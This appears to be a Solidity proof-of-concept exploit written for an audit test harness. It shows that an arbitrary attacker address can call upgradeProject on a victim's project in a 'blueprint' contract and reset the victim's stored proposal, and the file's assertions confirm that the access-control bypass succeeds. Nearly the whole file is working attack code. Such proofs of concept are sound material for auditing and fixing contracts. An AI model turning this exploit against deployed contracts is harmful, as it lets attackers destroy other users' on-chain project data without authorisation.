// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_146_L00_r1 is ExhibitHarness {
    function _createVictimProject(address victim, bytes32 pid) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = keccak256("victim-project");
        bytes32 req = _createVictimProject(victim, pid);
        assertTrue(req != bytes32(0), "proposal not created");

        (, bytes32 beforeProposal, ) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "no stored proposal");

        bytes memory data = abi.encodeWithSelector(bytes4(keccak256("upgradeProject(bytes32)")), pid);
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal, ) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal was not reset");
    }
}
